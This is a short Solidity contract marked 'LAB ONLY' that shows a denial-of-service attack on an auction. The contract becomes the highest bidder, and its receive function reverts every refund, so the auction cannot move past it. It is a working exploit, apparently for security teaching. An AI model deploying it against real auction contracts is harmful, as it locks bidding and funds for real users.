// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface IAuction {
    function bid() external payable;
}

/// @notice LAB ONLY. Becomes the highest bidder, then refuses every refund.
contract DoSAttacker {
    IAuction public auction;

    constructor(address _auction) {
        auction = IAuction(_auction);
    }

    function attack() external payable {
        auction.bid{value: msg.value}();
    }

    // Any ETH sent to this contract is rejected -> the refund always fails
    receive() external payable {
        revert("I refuse refunds");
    }
}
